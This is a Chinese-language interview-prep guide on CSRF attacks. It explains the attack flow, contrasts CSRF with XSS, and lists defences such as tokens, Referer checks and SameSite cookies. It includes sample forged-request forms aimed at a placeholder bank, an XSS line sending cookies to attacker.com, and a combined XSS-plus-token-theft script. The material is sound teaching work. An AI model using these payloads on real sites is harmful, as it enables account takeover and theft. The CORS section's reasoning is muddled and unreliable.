# CSRF 攻击面试模拟

## 一、面试官可能的提问方式

> "你了解 CSRF 攻击吗？能说一下什么是 CSRF 吗？"

> "CSRF 和 XSS 有什么区别？"

> "如何防范 CSRF 攻击？能说一下常见的防御手段吗？"

> "Cookie 的 SameSite 属性了解吗？"

---

## 二、核心知识点速览

### 什么是 CSRF？

```
┌─────────────────────────────────────────────────────────────────┐
│                     CSRF 攻击原理                                │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│   受害者(用户)              攻击者             服务器           │
│       │                      │                    │             │
│       │   1. 登录银行网站      │                    │             │
│       │───────────────────────>│                    │             │
│       │<───────────────────────│                    │             │
│       │   (获取 Session)       │                    │             │
│       │                      │                    │             │
│       │   2. 访问恶意网站      │                    │             │
│       │───────────────────────>│                    │             │
│       │                      │                    │             │
│       │   3. 隐藏的转账请求    │                    │             │
│       │───────────────────────>│─── 4. 携带 Cookie ──>│             │
│       │                      │     去转账           │             │
│       │<───────────────────────│<───────────────────│             │
│       │   (转账成功！)         │    (执行成功)       │             │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

### CSRF 攻击类型

```
┌─────────────────────────────────────────────────────────────────┐
│                      CSRF 攻击类型                               │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│   1. GET 类型                                                    │
│   <img src="http://bank.com/transfer?to=hacker&amount=10000">   │
│   访问就发起请求                                                 │
│                                                                  │
│   2. POST 类型                                                  │
│   <form action="http://bank.com/transfer" method="POST">        │
│     <input type="hidden" name="to" value="hacker">             │
│     <input type="hidden" name="amount" value="10000">          │
│   </form>                                                       │
│   <script>document.forms[0].submit()</script>                 │
│                                                                  │
│   3. 诱导点击                                                   │
│   <a href="http://bank.com/transfer?to=hacker&amount=10000">  │
│     免费领红包                                                   │
│   </a>                                                          │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

---

## 三、经典面试题

### 题目一：CSRF 基础概念

> "能解释一下什么是 CSRF 攻击吗？"

**✅ 参考答案：**

**CSRF 定义：**

CSRF (Cross-Site Request Forgery) = 跨站请求伪造

攻击者诱导用户访问恶意网站，恶意网站向用户已登录的网站发起请求，利用用户的身份执行非用户意愿的操作。

**攻击条件：**

1. 用户已登录目标网站
2. 用户访问了恶意网站
3. 目标网站没有有效的 CSRF 防御

**攻击流程：**

```
1. 用户登录银行网站，银行返回 Session Cookie
2. Cookie 保存在浏览器
3. 用户被诱导访问恶意网站
4. 恶意网站自动发起对银行的请求
5. 浏览器自动携带 Cookie
6. 服务器认为是用户发起的合法请求
7. 执行攻击者指定的操作
```

**🎯 回答要点：**

- CSRF 是"伪造用户请求"
- 利用的是用户的登录状态（Cookie）
- 服务器无法区分是用户主动还是被伪造的请求

---

### 题目二：CSRF vs XSS

> "CSRF 和 XSS 有什么区别？"

**✅ 参考答案：**

**对比表：**

| 特性 | CSRF | XSS |
|------|------|-----|
| 全称 | 跨站请求伪造 | 跨站脚本攻击 |
| 攻击目标 | 服务器 | 用户浏览器 |
| 原理 | 伪造请求 | 注入脚本 |
| 身份 | 利用 Cookie | 窃取 Cookie |
| 防御 | Token、验证来源 | 转义、过滤 |

**简单理解：**

```
CSRF：攻击者"借用"用户的身份发请求
      —— 你帮我转笔钱

XSS：攻击者在用户浏览器"执行"脚本
      —— 我在你的页面上执行我的脚本
```

**举例对比：**

```javascript
// CSRF：借用身份
// 恶意网站上的代码
fetch('http://bank.com/transfer?to=hacker&amount=10000');
// 浏览器自动带上 bank.com 的 Cookie
// 服务器以为是用户主动转账

// XSS：执行脚本
// 在评论中注入
<script>
  fetch('http://attacker.com?cookie=' + document.cookie);
</script>
// 任何访问该评论的用户都会泄露 Cookie### 题目三
```

---

：CSRF 防御方案

> "如何防范 CSRF 攻击？"

**✅ 参考答案：**

**1. CSRF Token**

```javascript
// 服务器生成 Token
// 每次请求带上 Token
// 服务器验证 Token

// 服务器端（Express）
const csrf = require('csurf');
app.use(csrf({ cookie: true }));

// 模板中
<form action="/transfer" method="POST">
  <input type="hidden" name="_csrf" value="<%= csrfToken %>">
  ...
</form>

// 或在请求头中
fetch('/api/data', {
  method: 'POST',
  headers: {
    'X-CSRF-Token': csrfToken
  }
});
```

**2. 验证 Referer/Origin**

```javascript
// 服务器检查请求来源
app.use((req, res, next) => {
  const referer = req.headers.referer;
  const origin = req.headers.origin;
  
  // 验证来源是否合法
  if (referer && referer.includes('mywebsite.com')) {
    next();
  } else {
    res.status(403).json({ error: 'Invalid referer' });
  }
});

// ⚠️ 可被绕过，不够安全
```

**3. SameSite Cookie**

```http
# 服务器设置 Cookie
Set-Cookie: session=xxx; SameSite=Strict
Set-Cookie: session=xxx; SameSite=Lax
```

| 值 | 说明 |
|-----|------|
| Strict | 最严格，完全禁止跨站请求携带 |
| Lax | 宽松，导航请求（GET）允许 |
| None | 不限制，需要配合 Secure（HTTPS） |

```javascript
// 最佳实践：Lax + Token 双重防护
Set-Cookie: session=xxx; SameSite=Lax; Secure; HttpOnly
```

**4. 双重验证**

```javascript
// 除了 Cookie，还需要额外验证
// 例如：验证码、密码、指纹等
```

---

### 题目四：SameSite Cookie

> "SameSite Cookie 有什么作用？能说一下三个值的区别吗？"

**✅ 参考答案：**

**SameSite 作用：**

防止 CSRF 攻击，控制 Cookie 是否随跨站请求一起发送。

**三个值对比：**

```http
# Strict - 最严格
Set-Cookie: session=xxx; SameSite=Strict

# Lax - 宽松（推荐）
Set-Cookie: session=xxx; SameSite=Lax

# None - 不限制
Set-Cookie: session=xxx; SameSite=None; Secure
```

**实际效果：**

```
用户访问 mysite.com

当从外部网站发起请求时：

Strict: ❌ 完全不携带 Cookie
Lax:    ✅ GET 请求（导航）携带
        ❌ POST 请求（表单）不携带
None:   ✅ 全部携带（需要 HTTPS）
```

**使用场景：**

```javascript
// 1. 银行网站 - 高度安全
Set-Cookie: session=xxx; SameSite=Strict; HttpOnly; Secure

// 2. 普通网站 - 需要体验
Set-Cookie: session=xxx; SameSite=Lax; HttpOnly; Secure

// 3. 需要跨站功能的
Set-Cookie: session=xxx; SameSite=None; Secure
```

---

### 题目五：前后端分离下的 CSRF

> "前后端分离项目怎么做 CSRF 防护？"

**✅ 参考答案：**

**前后端分离的挑战：**

1. 无法使用 Cookie Token（前端获取不到）
2. 跨域请求需要特殊处理
3. 每个请求都需要手动带上 Token

**解决方案：**

```javascript
// 1. 方案一：请求头传递 Token

// 后端：登录时返回 CSRF Token
app.post('/login', (req, res) => {
  const csrfToken = generateToken();
  res.cookie('csrf_token', csrfToken, { sameSite: 'lax' });
  res.json({ csrfToken });  // 同时返回给前端
});

// 前端：获取 Token 并在请求中携带
async function fetchData() {
  const csrfToken = getCsrfToken();  // 从 Cookie 或接口获取
  
  await fetch('/api/data', {
    method: 'POST',
    headers: {
      'X-CSRF-Token': csrfToken
    }
  });
}

// 2. 方案二：使用 JWT 并放在请求头

// 前端存储在 localStorage
localStorage.setItem('token', jwtToken);

// 请求时手动带上
fetch('/api/data', {
  headers: {
    'Authorization': `Bearer ${token}`
  }
});

// ⚠️ 注意：XSS 可以获取 localStorage
// 最佳方案：HttpOnly Cookie + 请求头

// 3. 方案三：刷新 Token 机制

// 定期刷新 CSRF Token
function refreshCsrfToken() {
  return fetch('/api/csrf-token')
    .then(res => res.json())
    .then(data => {
      setCsrfToken(data.csrfToken);
    });
}
```

---

## 四、面试官追问预测

### Q1: Token 怎么生成和验证？

> "CSRF Token 是怎么生成的？怎么验证有效性？"

**✅ 参考答案：**

**Token 生成：**

```javascript
// 服务器端生成
const crypto = require('crypto');

function generateCsrfToken() {
  return crypto.randomBytes(32).toString('hex');
}

// 存储方式：
// 1. 服务器端 Session 存储
// 2. 签名形式（不存储，直接验证）
const token = signCsrfToken({ userId, timestamp });

// 验证签名
function verifyCsrfToken(token) {
  try {
    const payload = verifySignature(token);
    // 检查过期
    if (Date.now() - payload.timestamp > 24 * 60 * 60 * 1000) {
      return false;  // 过期
    }
    return true;
  } catch (e) {
    return false;  // 无效
  }
}
```

---

### Q2: XSS 和 CSRF 结合会怎样？

> "如果同时存在 XSS 和 CSRF 漏洞，攻击者能做什么？"

**✅ 参考答案：**

**组合攻击的威力：**

```
1. XSS 获取 CSRF Token
   <script>
   fetch('/api/csrf-token')  // 获取 Token
   .then(r => r.text())
   .then(token => {
     fetch('/api/transfer?to=hacker&amount=10000', {
       headers: { 'X-CSRF-Token': token }
     });
   });
   </script>

2. 绕过 SameSite=Lax
   虽然设置了 Lax，但 XSS 可以发起 POST 请求

3. 完全控制用户账户
   - 修改密码
   - 修改邮箱
   - 转账
   - 发消息
```

**防御：**

```javascript
// 1. 修复 XSS 漏洞（根本）
// 2. 使用 SameSite=Strict
// 3. 增加二次验证
// 4. 敏感操作需要用户确认
```

---

### Q3: CORS 和 CSRF 的关系？

> "CORS 和 CSRF 有什么关系？"

**✅ 参考答案：**

**两者的区别：**

```
CORS: 跨域资源共享
      - 控制谁可以访问我的 API
      - 浏览器同源策略的安全机制

CSRF: 跨站请求伪造
      - 防止伪造请求
      - 保护用户数据安全
```

**CORS 不能防御 CSRF：**

```javascript
// 即使设置了 CORS
app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', 'https://attacker.com');
  res.setHeader('Access-Control-Allow-Credentials', 'true');
  next();
});

// 攻击者仍然可以：
// 1. 用户登录攻击者网站
// 2. 攻击者发起对目标的请求（带用户 Cookie）
// 3. CORS 会允许，因为是用户主动发起的

// ⚠️ 所以：CORS 和 CSRF 防御要分开做
```

---

## 五、回答技巧总结

### 核心得分点

1. ✅ 能解释 CSRF 的攻击原理
2. ✅ 能对比 CSRF 和 XSS 的区别
3. ✅ 能列举 CSRF 的防御方案
4. ✅ 能说明 SameSite Cookie 的三个值
5. ✅ 能说明前后端分离下的 CSRF 防护

### 常见扣分点

1. ❌ 说不清 CSRF 的攻击流程
2. ❌ 分不清 CSRF 和 XSS
3. ❌ 不知道 SameSite 的区别
4. ❌ 认为有了 CORS 就不需要 CSRF 防护

---

## 六、自检清单

- [ ] 能解释 CSRF 攻击原理
- [ ] 能画出 CSRF 攻击流程图
- [ ] 能对比 CSRF 和 XSS 的区别
- [ ] 能列举至少 3 种 CSRF 防御方案
- [ ] 能说明 SameSite 三个值的区别
- [ ] 能说明前后端分离项目的 CSRF 防护
- [ ] 能回答 Token 生成的原理
